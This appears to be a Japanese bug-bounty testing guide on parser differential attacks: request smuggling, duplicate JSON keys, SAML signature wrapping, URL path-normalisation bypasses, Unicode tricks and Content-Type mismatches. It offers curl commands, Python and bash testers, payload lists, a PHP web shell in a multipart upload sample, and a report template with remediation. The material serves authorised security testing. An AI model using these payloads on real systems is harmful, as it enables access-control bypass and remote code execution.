# Parser Differential Attack Patterns

> PortSwigger Top 10 Web Hacking Techniques 2025: #10
> Bug Bounty Range: $3,000 - $20,000

## Overview

Parser Differential（パーサー差異攻撃）は、多層アーキテクチャにおける各コンポーネント（WAF、リバースプロキシ、アプリケーションサーバー、バックエンド）のパーサー実装の差異を悪用する攻撃手法。フロントエンドとバックエンドで同じ入力を異なる方法で解釈する場合、セキュリティチェックのバイパスが可能になる。

---

## 1. HTTP パーサー差異

### 概要
フロントプロキシ（Nginx, Apache, CDN）とバックエンドサーバー（Node.js, Gunicorn, Tomcat）がHTTPリクエストを異なる方法でパースする。

### パターン A: ヘッダー重複
```http
GET /admin HTTP/1.1
Host: target.com
X-Forwarded-For: 127.0.0.1
X-Forwarded-For: attacker.com
```
- フロントプロキシ: 最初のヘッダーを使用 → `127.0.0.1` → 通過
- バックエンド: 最後のヘッダーを使用 → `attacker.com`
- または逆のパターン

### パターン B: ヘッダー名の解釈差異
```http
GET /admin HTTP/1.1
Host: target.com
Transfer-Encoding: chunked
Transfer_Encoding: chunked
```
- Nginx: アンダースコアヘッダーを無視（`proxy_pass_request_headers`設定依存）
- バックエンド: アンダースコアをハイフンに変換して処理

### パターン C: Content-Length の矛盾
```http
POST /api HTTP/1.1
Host: target.com
Content-Length: 0
Content-Length: 50

{"admin": true, "action": "delete_user", "id": 1}
```
- フロントプロキシ: 最初の `Content-Length: 0` → ボディなし → WAFチェックスキップ
- バックエンド: 最後の `Content-Length: 50` → ボディを読み取り

### テスト手順
```bash
# ヘッダー重複テスト
curl -v "https://target.com/admin" \
  -H "X-Forwarded-For: 127.0.0.1" \
  -H "X-Forwarded-For: 8.8.8.8"

# Transfer-Encoding obfuscation テスト
# パターン1: スペース追加
curl -v "https://target.com/" \
  -H "Transfer-Encoding: chunked " \
  -H "Content-Length: 0"

# パターン2: 大文字小文字混合
curl -v "https://target.com/" \
  -H "Transfer-Encoding: Chunked"

# パターン3: 改行挿入
curl -v "https://target.com/" \
  --header $'Transfer-Encoding:\x0dchunked'

# パターン4: タブ文字
curl -v "https://target.com/" \
  -H $'Transfer-Encoding:\tchunked'
```

---

## 2. JSON パーサー差異

### 概要
JSONパーサーの実装差異を悪用。特に重複キー、コメント、数値精度、Unicode処理の差異が攻撃に利用される。

### パターン A: 重複キーの処理
```json
{
  "user": "admin",
  "role": "user",
  "user": "guest"
}
```
- **Python (json)**: 最後の値を使用 → `user = "guest"`
- **Go (encoding/json)**: 最後の値を使用 → `user = "guest"`
- **PHP (json_decode)**: 最後の値を使用 → `user = "guest"`
- **Java (Gson)**: 最後の値を使用 → `user = "guest"`
- **Java (Jackson)**: 最後の値を使用 → `user = "guest"`
- **Ruby (JSON.parse)**: 最後の値を使用 → `user = "guest"`

典型的な攻撃: フロントエンドのバリデーションが最初の値をチェックし、バックエンドが最後の値を使用する場合。

```json
{
  "role": "user",
  "data": "legitimate",
  "role": "admin"
}
```

### パターン B: Unicode エスケープの処理
```json
{
  "\u0061dmin": true
}
```
- 一部パーサー: `admin` として処理
- 他のパーサー: `\u0061dmin` のまま処理（リテラル文字列）

### パターン C: コメントの処理
```json
{
  "role": "user"
  // "role": "admin"
}
```
- JSON5 / 一部ライブラリ: コメントを無視
- 標準JSON: パースエラー

### パターン D: 数値精度
```json
{
  "amount": 999999999999999999999999999999,
  "userId": 9007199254740993
}
```
- JavaScript: IEEE 754 double precision → 精度損失
- Python: 任意精度整数 → 正確な値を保持
- Integer overflow → 権限チェックバイパスの可能性

### テスト手順
```bash
# 重複キーテスト
curl -X POST "https://target.com/api/update-profile" \
  -H "Content-Type: application/json" \
  -d '{"role":"user","data":"test","role":"admin"}'

# Unicode エスケープテスト
curl -X POST "https://target.com/api/action" \
  -H "Content-Type: application/json" \
  -d '{"\u0072\u006f\u006c\u0065":"admin"}'

# 大きな数値テスト
curl -X POST "https://target.com/api/transfer" \
  -H "Content-Type: application/json" \
  -d '{"amount": 9007199254740993, "to": "attacker"}'

# Null byte in JSON key
curl -X POST "https://target.com/api/update" \
  -H "Content-Type: application/json" \
  -d '{"role\u0000admin":"admin"}'
```

### 検出スクリプト
```python
#!/usr/bin/env python3
"""JSON Parser Differential Tester"""
import requests
import json

TARGET = "https://target.com/api/endpoint"
HEADERS = {"Content-Type": "application/json"}

# Test payloads for parser differential
payloads = [
    # Duplicate keys
    '{"role":"user","role":"admin"}',
    # Unicode escape
    '{"\u0072ole":"admin"}',
    # Nested override
    '{"user":{"role":"user"},"user":{"role":"admin"}}',
    # Trailing comma (non-standard)
    '{"role":"admin",}',
    # Scientific notation
    '{"id": 1e1}',
    # Negative zero
    '{"id": -0}',
    # Very long key
    '{"' + 'A' * 10000 + '":"overflow","role":"admin"}',
]

for i, payload in enumerate(payloads):
    try:
        resp = requests.post(TARGET, headers=HEADERS, data=payload, timeout=10)
        print(f"Payload {i+1}: Status={resp.status_code}, Body={resp.text[:200]}")
    except Exception as e:
        print(f"Payload {i+1}: Error={e}")
```

---

## 3. XML パーサー差異 (SAML特化)

### 概要
SAML認証でのXML署名検証とXMLパースの差異を悪用する。署名検証エンジンとアプリケーションが異なるXMLノードを参照する場合、署名バイパスが可能。

### パターン A: XML Signature Wrapping
```xml
<samlp:Response>
  <saml:Assertion ID="original">
    <!-- 正規の署名済みアサーション -->
    <saml:Subject>
      <saml:NameID>user@example.com</saml:NameID>
    </saml:Subject>
  </saml:Assertion>

  <!-- 攻撃者が追加したアサーション -->
  <saml:Assertion ID="evil">
    <saml:Subject>
      <saml:NameID>admin@example.com</saml:NameID>
    </saml:Subject>
  </saml:Assertion>
</samlp:Response>
```
- 署名検証: ID="original" のアサーションを検証 → 有効
- アプリケーション: 最後のアサーション（ID="evil"）を使用 → admin としてログイン

### パターン B: コメントインジェクション
```xml
<saml:NameID>user@evil.com<!-- -->.target.com</saml:NameID>
```
- XMLパーサーA: コメントを除去 → `user@evil.com.target.com`
- XMLパーサーB: コメント前で切り詰め → `user@evil.com`

### パターン C: 名前空間の操作
```xml
<saml:Assertion xmlns:saml="http://evil.com/saml">
  <saml:Subject>
    <saml:NameID>admin</saml:NameID>
  </saml:Subject>
</saml:Assertion>
```

### テスト手順
```bash
# SAML Response の取得（Burp Suite で傍受）
# 1. 正規のSAML Responseをbase64デコード
echo "$SAML_RESPONSE" | base64 -d | xmllint --format -

# 2. コメントインジェクション
# NameID の値にコメントを挿入
# user@target.com → user@attacker.com<!-- -->.target.com

# 3. Assertion 複製
# 署名済み Assertion をコピーし、NameID を変更した未署名 Assertion を追加

# 4. テスト送信
curl -X POST "https://target.com/saml/acs" \
  -H "Content-Type: application/x-www-form-urlencoded" \
  -d "SAMLResponse=$(echo '<modified_xml>' | base64 -w0)"
```

---

## 4. URL パーサー差異

### 概要
URLのパス正規化処理がコンポーネント間で異なる場合、パスベースのアクセス制御をバイパスできる。

### パス正規化ペイロード
```
# 基本パターン
/admin                    → 正規パス
//admin                   → パスの先頭に二重スラッシュ
/./admin                  → カレントディレクトリ参照
/../admin                 → 親ディレクトリ参照
/admin/..                 → 正規化後に / になる場合
/ADMIN                    → 大文字小文字（Windows/IIS）
/admin%00                 → Null byte
/admin%20                 → スペース
/admin/                   → トレイリングスラッシュ
/admin;                   → セミコロン（Tomcat）
/admin..;/                → パストラバーサル（Spring/Tomcat）
/admin%2f                 → エンコードされたスラッシュ
/admin%252f               → ダブルエンコード
/.;/admin                 → Tomcat path parameter
/admin#                   → フラグメント
/admin?                   → クエリ文字列開始
```

### フレームワーク別の差異
```
Nginx:
  /admin/../secret  → 正規化 → /secret（直接アクセス）
  /%2e%2e/secret    → 正規化しない → 404

Apache:
  /admin/../secret  → 正規化 → /secret
  /admin%2f..%2fsecret → AllowEncodedSlashes設定依存

Tomcat / Spring:
  /admin;jsessionid=x/../secret → ;以降をパラメータとして扱い、正規化
  /admin/..;/secret → バイパス可能な場合あり

Node.js (Express):
  /admin/../secret → path.resolve() で正規化
  /admin%2F..%2Fsecret → デコード後に正規化しない場合あり

IIS:
  /admin/..%5c../secret → バックスラッシュの処理差異
  /ADMIN → 大文字小文字を区別しない
```

### テスト手順
```bash
#!/bin/bash
TARGET="https://target.com"
PROTECTED_PATH="/admin/dashboard"

# パスバイパスペイロードリスト
payloads=(
  "/admin/dashboard"
  "//admin/dashboard"
  "/./admin/dashboard"
  "/admin/./dashboard"
  "/admin/../admin/dashboard"
  "/admin%2fdashboard"
  "/admin%252fdashboard"
  "/.;/admin/dashboard"
  "/admin;/dashboard"
  "/admin..;/dashboard"
  "/Admin/Dashboard"
  "/ADMIN/DASHBOARD"
  "/admin/dashboard/"
  "/admin/dashboard%00"
  "/admin/dashboard%20"
  "/admin/dashboard%09"
  "/admin/dashboard..;/"
  "/admin/dashboard#"
  "/admin/dashboard?"
  "/%61%64%6d%69%6e/dashboard"
  "/admin/dashboard%23"
)

for payload in "${payloads[@]}"; do
  status=$(curl -s -o /dev/null -w "%{http_code}" "${TARGET}${payload}")
  if [ "$status" != "403" ] && [ "$status" != "401" ] && [ "$status" != "404" ]; then
    echo "[INTERESTING] ${payload} → HTTP ${status}"
  else
    echo "[BLOCKED] ${payload} → HTTP ${status}"
  fi
done
```

---

## 5. Unicode 正規化差異

### 概要
Unicodeの正規化方式（NFC, NFD, NFKC, NFKD）の処理差異を悪用する。入力バリデーションと実際の処理で異なる正規化が適用される場合にバイパスが可能。

### Unicode 正規化パターン
```
文字: "admin"
NFC:  admin (変化なし)
NFD:  admin (変化なし)

文字: "\uff41\uff44\uff4d\uff49\uff4e" (全角 admin)
NFKC: admin (半角に正規化)
NFC:  ａｄｍｉｎ (変化なし - 全角のまま)

文字: "ﬁ" (fi ligature, U+FB01)
NFKC: "fi" (2文字に分解)
NFC:  "ﬁ" (変化なし)

文字: "℀" (Account Of, U+2100)
NFKC: "a/c"
```

### 攻撃パターン
```python
# WAFバイパス: 全角文字でSQLインジェクション
# ＇ ＯＲ ＇１＇＝＇１
# NFKC正規化後: ' OR '1'='1

# ユーザー名の偽装
# "ａdmin" (最初が全角a) → NFKC正規化で "admin" になる
# バリデーション: "ａdmin" ≠ "admin" → 登録許可
# ログイン時: NFKC正規化 → "admin" → 管理者としてログイン

# Homoglyph攻撃
# "аdmin" (最初がキリル文字 а, U+0430)
# 見た目は "admin" と同一だが異なる文字列
```

### テスト手順
```python
#!/usr/bin/env python3
"""Unicode Normalization Differential Tester"""
import requests
import unicodedata

TARGET = "https://target.com"

# ユーザー名登録での正規化差異テスト
usernames = [
    "admin",           # 正規
    "\uff41dmin",      # 全角a + dmin
    "ａｄｍｉｎ",      # 全角 admin
    "\u0430dmin",      # キリル文字 а + dmin
    "ad\u200bmin",     # ゼロ幅スペース挿入
    "admin\u200e",     # LTR mark 付加
    "ad\u00admin",     # soft hyphen 挿入
    "adm\u0131n",      # ドットなしi (トルコ語)
]

for username in usernames:
    nfkc = unicodedata.normalize('NFKC', username)
    nfc = unicodedata.normalize('NFC', username)
    print(f"Input: {repr(username)}")
    print(f"  NFKC: {repr(nfkc)}")
    print(f"  NFC:  {repr(nfc)}")
    print(f"  Equals 'admin' after NFKC: {nfkc == 'admin'}")
    print()

    # 登録テスト
    resp = requests.post(f"{TARGET}/api/register", json={
        "username": username,
        "password": "test1234"
    })
    print(f"  Register response: {resp.status_code}")
```

---

## 6. Content-Type パーサー差異

### 概要
`Content-Type` ヘッダーとリクエストボディの解釈差異を悪用する。

### パターン A: multipart/form-data バウンダリ
```http
POST /upload HTTP/1.1
Content-Type: multipart/form-data; boundary=----WebKitFormBoundary; boundary=EVIL

------WebKitFormBoundary
Content-Disposition: form-data; name="file"; filename="safe.txt"
Content-Type: text/plain

safe content
------EVIL
Content-Disposition: form-data; name="file"; filename="evil.php"
Content-Type: application/x-php

<?php system($_GET['cmd']); ?>
------EVIL--
```
- フロントエンド: 最初のboundaryを使用 → safe.txt を検証 → 通過
- バックエンド: 最後のboundaryを使用 → evil.php を処理

### パターン B: Content-Type と実際のボディの不一致
```http
POST /api/data HTTP/1.1
Content-Type: application/x-www-form-urlencoded

{"role":"admin","action":"delete"}
```
- WAF: form-urlencoded として解析 → JSON構造を認識せず → 通過
- バックエンド: ボディ内容からJSONとして自動判定 → `role=admin` として処理

### パターン C: charset の差異
```http
POST /api HTTP/1.1
Content-Type: application/json; charset=ibm037

ÕÈ@é@Å|Ö@ÈÈè...
```
- WAF: charsetを無視し、ボディをUTF-8として解析 → 不明なバイト列 → 通過
- バックエンド: IBM037として正しくデコード → SQLインジェクションペイロード

### テスト手順
```bash
# Content-Type 不一致テスト
# WAF バイパス: URLエンコードとしてContent-Type設定、実際はJSON
curl -X POST "https://target.com/api/data" \
  -H "Content-Type: application/x-www-form-urlencoded" \
  -d '{"admin":true}'

# charset テスト
curl -X POST "https://target.com/api/data" \
  -H "Content-Type: application/json; charset=utf-7" \
  -d '+ADw-script+AD4-alert(1)+ADw-/script+AD4-'

# multipart boundary 重複テスト
curl -X POST "https://target.com/upload" \
  -H "Content-Type: multipart/form-data; boundary=A; boundary=B" \
  --data-binary $'--A\r\nContent-Disposition: form-data; name="file"; filename="safe.txt"\r\n\r\nsafe\r\n--B\r\nContent-Disposition: form-data; name="file"; filename="evil.php"\r\n\r\n<?php system($_GET["cmd"]); ?>\r\n--B--'
```

---

## 7. Chunk Encoding 差異 (HTTP Request Smuggling)

### 概要
`Transfer-Encoding: chunked` の解釈差異を利用したHTTPリクエストスマグリング。

### CL.TE (Content-Length → Transfer-Encoding)
```http
POST / HTTP/1.1
Host: target.com
Content-Length: 13
Transfer-Encoding: chunked

0

SMUGGLED
```
- フロントエンド: Content-Length を優先 → 13バイト読み取り
- バックエンド: Transfer-Encoding を優先 → `0\r\n\r\n` でリクエスト終了 → "SMUGGLED" が次のリクエストの先頭に

### TE.CL (Transfer-Encoding → Content-Length)
```http
POST / HTTP/1.1
Host: target.com
Content-Length: 3
Transfer-Encoding: chunked

8
SMUGGLED
0

```
- フロントエンド: Transfer-Encoding を優先 → chunk全体を読み取り
- バックエンド: Content-Length を優先 → 3バイトのみ読み取り → 残りが次のリクエストに

### Transfer-Encoding Obfuscation
```http
# 各パターンでフロントエンドがchunkedと認識しない場合がある
Transfer-Encoding: xchunked
Transfer-Encoding : chunked
Transfer-Encoding: chunked
Transfer-Encoding: x
Transfer-Encoding:[tab]chunked
[space]Transfer-Encoding: chunked
X: x[\n]Transfer-Encoding: chunked
Transfer-Encoding: chunk
Transfer-Encoding: cHuNkEd
```

### テスト手順
```python
#!/usr/bin/env python3
"""HTTP Request Smuggling Detector"""
import socket
import ssl
import time

def send_raw(host, port, data, use_ssl=True):
    """Send raw HTTP request"""
    sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    sock.settimeout(10)

    if use_ssl:
        context = ssl.create_default_context()
        sock = context.wrap_socket(sock, server_hostname=host)

    sock.connect((host, port))
    sock.send(data.encode())

    response = b""
    try:
        while True:
            chunk = sock.recv(4096)
            if not chunk:
                break
            response += chunk
    except socket.timeout:
        pass

    sock.close()
    return response

def test_cl_te(host, port=443):
    """Test CL.TE smuggling"""
    # タイミングベース検出: smuggled リクエストがタイムアウトを引き起こすか
    payload = (
        f"POST / HTTP/1.1\r\n"
        f"Host: {host}\r\n"
        f"Content-Type: application/x-www-form-urlencoded\r\n"
        f"Content-Length: 4\r\n"
        f"Transfer-Encoding: chunked\r\n"
        f"\r\n"
        f"1\r\n"
        f"Z\r\n"
        f"Q"  # incomplete chunk → timeout if TE is used by backend
    )

    start = time.time()
    try:
        resp = send_raw(host, port, payload)
    except:
        pass
    elapsed = time.time() - start

    if elapsed > 5:
        print(f"[POSSIBLE CL.TE] Response took {elapsed:.2f}s (timeout indicates backend uses TE)")
    else:
        print(f"[UNLIKELY CL.TE] Response took {elapsed:.2f}s")

def test_te_cl(host, port=443):
    """Test TE.CL smuggling"""
    payload = (
        f"POST / HTTP/1.1\r\n"
        f"Host: {host}\r\n"
        f"Content-Type: application/x-www-form-urlencoded\r\n"
        f"Content-Length: 6\r\n"
        f"Transfer-Encoding: chunked\r\n"
        f"\r\n"
        f"0\r\n"
        f"\r\n"
        f"X"  # extra data → if CL is used by backend, this is part of next request
    )

    start = time.time()
    try:
        resp = send_raw(host, port, payload)
    except:
        pass
    elapsed = time.time() - start

    if elapsed > 5:
        print(f"[POSSIBLE TE.CL] Response took {elapsed:.2f}s")
    else:
        print(f"[UNLIKELY TE.CL] Response took {elapsed:.2f}s")

if __name__ == "__main__":
    import sys
    host = sys.argv[1] if len(sys.argv) > 1 else "target.com"
    print(f"Testing {host} for HTTP Request Smuggling...")
    test_cl_te(host)
    test_te_cl(host)
```

---

## 多層アーキテクチャの特定

### 検出手法
```bash
# Step 1: アーキテクチャの特定
# サーバーヘッダーの確認
curl -s -D - "https://target.com/" | grep -i "server\|x-powered-by\|via\|x-served-by\|x-cache"

# Step 2: CDN/WAFの特定
curl -s -D - "https://target.com/" | grep -i "cf-ray\|x-amz\|x-azure\|x-cdn\|x-akamai"

# Step 3: エラーページの差異（各層が異なるエラーページを返す）
curl -s "https://target.com/nonexistent-path-12345" | head -20
curl -s "https://target.com/%00" | head -20
curl -s "https://target.com/..;/" | head -20

# Step 4: HTTP/2 ダウングレード確認
curl -s -D - --http2 "https://target.com/" | grep -i "http/"
curl -s -D - --http1.1 "https://target.com/" | grep -i "http/"
```

---

## 総合テスト手順テンプレート

```
Phase 1: アーキテクチャ偵察
  [ ] サーバーヘッダーの確認 (Server, X-Powered-By, Via)
  [ ] CDN/WAF の特定
  [ ] エラーページの差異分析
  [ ] HTTP バージョンの確認 (HTTP/1.1, HTTP/2)

Phase 2: HTTP パーサー差異テスト
  [ ] ヘッダー重複テスト
  [ ] Transfer-Encoding obfuscation テスト
  [ ] Content-Length 矛盾テスト
  [ ] HTTP Request Smuggling テスト (CL.TE, TE.CL)

Phase 3: JSON パーサー差異テスト
  [ ] 重複キーテスト
  [ ] Unicode エスケープテスト
  [ ] 数値精度テスト
  [ ] 非標準JSON構文テスト

Phase 4: URL パーサー差異テスト
  [ ] パス正規化バイパスペイロード (全パターン)
  [ ] エンコードバイパス (シングル/ダブルエンコード)
  [ ] フレームワーク固有パストラバーサル

Phase 5: Content-Type 差異テスト
  [ ] Content-Type とボディの不一致
  [ ] charset の差異悪用
  [ ] multipart boundary 重複

Phase 6: 影響の確認
  [ ] アクセス制御バイパスの確認
  [ ] WAF ルールバイパスの確認
  [ ] データ改竄の可能性確認
```

---

## Bug Bounty レポートテンプレート

```
Title: Parser Differential leads to [ACL Bypass / WAF Bypass / Request Smuggling] via [specific technique]

Severity: High-Critical (CVSS 7.5-9.8)

Description:
A parser differential exists between [frontend component] and [backend component]
in how they process [HTTP headers / JSON / URLs / Content-Type]. This allows an
attacker to bypass [security control] by crafting a request that is interpreted
differently by each component.

Architecture:
Client → [CDN/WAF] → [Reverse Proxy] → [Application Server]

Steps to Reproduce:
1. Send the following HTTP request:
   [Include raw HTTP request]
2. The [frontend] interprets the request as [X]
3. The [backend] interprets the request as [Y]
4. This results in [security bypass / data access / code execution]

Impact:
- [Specific impact: ACL bypass, WAF bypass, data exfiltration, etc.]
- Affects all users behind the [component]

Remediation:
- Normalize inputs at the edge before passing to backend
- Use the same parser library across all components
- Reject ambiguous requests (duplicate headers, conflicting CL/TE)
- Implement strict HTTP parsing (reject non-RFC-compliant requests)

Bounty Range: $3,000 - $20,000 depending on impact
```
